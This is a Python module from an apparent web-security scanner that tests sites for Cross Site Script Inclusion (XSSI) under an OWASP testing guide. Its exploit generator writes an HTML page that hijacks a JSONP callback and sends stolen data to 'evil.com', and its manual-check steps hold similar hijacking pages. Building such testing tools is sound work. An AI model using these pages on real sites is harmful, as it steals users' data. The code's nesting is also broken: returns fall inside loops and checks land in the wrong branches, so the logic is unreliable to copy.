# modules/clnt/clnt_13.py
"""
WSTG-CLNT-13: Testing for Cross Site Script Inclusion (XSSI)
OWASP Web Security Testing Guide v4.2
Version: Production 1.0
"""

import re
import json
from typing import List, Dict, Optional
import urllib.parse

from modules.base import BaseModule, Vulnerability, Severity
from utils.payload_loader import load_payloads
from core.exceptions import ModuleExecutionError

class WSTG_CLNT_13(BaseModule):
    """
    Module de test des inclusions de scripts cross-site (XSSI)
    Détecte les fuites de données via inclusions JavaScript
    """

    def __init__(self, target: str, config: Dict):
        super().__init__(target, config)
        self.name = "Testing for Cross Site Script Inclusion (XSSI)"
        self.wstg_id = "WSTG-CLNT-13"
        self.description = "Test for sensitive data exposure via script inclusions"

        # Endpoints sensibles
        self.sensitive_endpoints = [
        '/api/user',
        '/api/profile',
        '/api/data',
        '/user.js',
        '/data.js',
        '/config.js',
        '/settings.js',
        '/profile.js',
        '/jsonp',
        '/callback',
        '/json?callback=',
        '/api?callback='
        ]

        # Patterns de données sensibles
        self.sensitive_data = [
        (r'"token":"[^"]+"', 'Token'),
        (r'"password":"[^"]+"', 'Password'),
        (r'"email":"[^"]+"', 'Email'),
        (r'"ssn":"[^"]+"', 'SSN'),
        (r'"credit_card":"[^"]+"', 'Credit card'),
        (r'"api_key":"[^"]+"', 'API key'),
        (r'"secret":"[^"]+"', 'Secret'),
        (r'var\s+user\s*=\s*\{', 'User object'),
        (r'var\s+config\s*=\s*\{', 'Configuration')
        ]

        # Fonctions de callback JSONP courantes
        self.jsonp_callbacks = [
        'callback',
        'jsonp',
        'jsonCallback',
        'jsonpCallback',
        'cb',
        'function',
        'handleResponse'
        ]

    async def scan(self) -> List[Vulnerability]:
        """
        Mode scan - Recherche de vulnérabilités XSSI
        """
        self.logger.info(f" Scan XSSI sur {self.target}")

        try:
            # 1. Tester les endpoints sensibles
            for endpoint in self.sensitive_endpoints:
                await self._test_endpoint(endpoint)

                # 2. Chercher des inclusions JavaScript dans la page
                await self._analyze_script_inclusions()

                # 3. Tester les fuites via erreurs
                await self._test_error_leaks()

            return self.vulnerabilities

        except Exception as e:
            self.logger.error(f"Erreur lors du scan: {e}")
            raise ModuleExecutionError(self.wstg_id, str(e))

    async def exploit(self) -> List[Vulnerability]:
        """
        Mode exploitation - Extraction de données via XSSI
        """
        self.logger.info(f" Exploitation XSSI sur {self.target}")

        confirmed = []

        for vuln in self.vulnerabilities:
            if vuln.category == 'xssi':
                # Générer une page d'exploitation
                exploit = self._generate_xssi_exploit(vuln)

                vuln.confirmed = True
                vuln.exploit_page = exploit
                vuln.manual_check = self._get_manual_verification(vuln)
                confirmed.append(vuln)

                return confirmed

    async def _test_endpoint(self, endpoint: str):
        """
        Teste un endpoint pour les fuites XSSI
        """
        url = urllib.parse.urljoin(self.target, endpoint)

        try:
            response, status, headers = await self.http.get(url)

            if await self.looks_found(url, status, response):
                # Vérifier le type de contenu
                content_type = headers.get('content-type', '')

                # Si c'est du JavaScript ou du JSON
                if 'javascript' in content_type or 'json' in content_type or endpoint.endswith('.js'):
                    issues = self._analyze_script_content(response, url)

                    if issues:
                        vuln = Vulnerability(
                        id=f"{self.wstg_id}-ENDPOINT-{len(self.vulnerabilities)+1}",
                        name="XSSI Vulnerable Endpoint",
                        description=f"Endpoint {endpoint} may leak sensitive data",
                        severity=Severity.HIGH,
                        cvss=7.5,
                        url=url,
                        category='xssi',
                        issues=issues,
                        evidence='\n'.join(issues[:3]),
                        solution=self._get_xssi_solution(),
                        references=[
                        "https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/11-Client_Side_Testing/13-Testing_for_Cross_Site_Script_Inclusion"
                        ]
                        )
                        self.vulnerabilities.append(vuln)

        except Exception as e:
            pass

    def _analyze_script_content(self, content: str, url: str) -> List[str]:
        """
        Analyse le contenu d'un script pour les fuites
        """
        issues = []

        # Chercher des données sensibles
        for pattern, desc in self.sensitive_data:
            if re.search(pattern, content, re.IGNORECASE):
                issues.append(f"Contains {desc}")

                # Vérifier les fonctions JSONP
                for callback in self.jsonp_callbacks:
                    if f'{callback}(' in content:
                        issues.append(f"JSONP endpoint with {callback} parameter")

                        # Vérifier les objets globaux
                        if re.search(r'var\s+\w+\s*=\s*\{', content):
                            issues.append("Global object definition - may be accessible cross-origin")

                            return issues

    async def _analyze_script_inclusions(self):
        """
        Analyse les inclusions de scripts dans la page
        """
        try:
            response, status, headers = await self.http.get(self.target)

            # Chercher les balises script
            script_pattern = r'<script[^>]*src=["\']([^"\']+)["\'][^>]*>'
            scripts = re.findall(script_pattern, response, re.IGNORECASE)

            for script in scripts:
                if script.startswith('http'):
                    script_url = script
                else:
                    script_url = urllib.parse.urljoin(self.target, script)

                    # Vérifier si le script est cross-origin
                    if self.target not in script_url:
                        vuln = Vulnerability(
                        id=f"{self.wstg_id}-INCLUDE-{len(self.vulnerabilities)+1}",
                        name="Cross-Origin Script Inclusion",
                        description=f"Cross-origin script included: {script}",
                        severity=Severity.INFO,
                        cvss=2.0,
                        url=script_url,
                        category='xssi',
                        evidence=f"Script from: {script_url}",
                        solution="Verify integrity of cross-origin scripts",
                        references=[]
                        )
                        self.vulnerabilities.append(vuln)

        except Exception as e:
            pass

    async def _test_error_leaks(self):
        """
        Teste les fuites via les erreurs JavaScript
        """
        # Simuler des erreurs en incluant des scripts
        error_test = '''
        <html>
        <body>
        <script src="https://nonexistent.xxx/script.js"></script>
        <script>
        // Test d'erreur
        undefinedFunction();
        </script>
        </body>
        </html>
        '''

        # Note: Ce test nécessite un navigateur réel
        pass

    def _generate_xssi_exploit(self, vuln: Vulnerability) -> str:
        """
        Génère une page d'exploitation XSSI
        """
        return f'''
        <html>
        <head>
        <title>XSSI Exploit</title>
        </head>
        <body>
        <h1>XSSI Data Exfiltration</h1>
        <div id="result"></div>

        <script>
        // Redéfinir une fonction pour capturer les données
        function callback(data) {{
        document.getElementById('result').innerHTML =
        '<pre>' + JSON.stringify(data, null, 2) + '</pre>';
        // Envoyer les données volées
        fetch('http://evil.com/steal?data=' + encodeURIComponent(JSON.stringify(data)));
        }}

        // Inclure le script vulnérable
        var script = document.createElement('script');
        script.src = '{vuln.url}?callback=callback';
        document.head.appendChild(script);
        </script>

        <p>Si des données apparaissent ci-dessus, le site est vulnérable aux XSSI.</p>
        </body>
        </html>
        '''

    def _get_xssi_solution(self) -> str:
        """
        Retourne la solution pour les XSSI
        """
        return """
        Pour protéger contre les XSSI:

        1. Authentification:
        - Vérifier l'authentification pour les endpoints sensibles
        - Utiliser des tokens CSRF

        2. Format des réponses:
        - Éviter le JSONP (préférer CORS)
        - Pour JSON, ne pas le rendre exécutable

        3. Protection des données:
        - Ne pas inclure de données sensibles dans les fichiers JavaScript
        - Utiliser des API avec authentification

        4. En-têtes de sécurité:
        - X-Content-Type-Options: nosniff
        - Content-Disposition: attachment

        5. Techniques de protection:
        - Faire commencer les réponses JSON par while(1);
        - Utiliser des tokens aléatoires dans les noms de fonctions
        - Valider l'origine des requêtes

        6. Prévention de l'exécution:
        - Pour les données JSON, les rendre non exécutables
        - Exemple: {"data": "..."} (objet JSON valide mais pas JavaScript exécutable)
        """

    def _get_manual_verification(self, vuln: Vulnerability) -> Dict:
        """
        Génère les instructions de vérification manuelle
        """
        return {
        'title': "Vérification manuelle - XSSI",
        'steps': [
        f"1. Accédez à: {vuln.url}",
        "2. Vérifiez si la réponse contient des données sensibles",
        "3. Essayez d'inclure le script dans une page malveillante:",
        " <script src='" + vuln.url + "?callback=steal'></script>",
        "4. Définissez une fonction steal() dans la console",
        "5. Observez si les données sont passées à la fonction"
        ],
        'tools': f'''
        # Tester un endpoint JSONP
        curl "{vuln.url}?callback=test"

        # Dans la console navigateur
        function test(data) {{ console.log(data); }}
        var script = document.createElement('script');
        script.src = "{vuln.url}?callback=test";
        document.head.appendChild(script);

        # Page d'exploitation simple
        <html>
        <script>
        function leak(data) {{
        alert(JSON.stringify(data));
        }}
        </script>
        <script src="{vuln.url}?callback=leak"></script>
        </html>
        '''
        }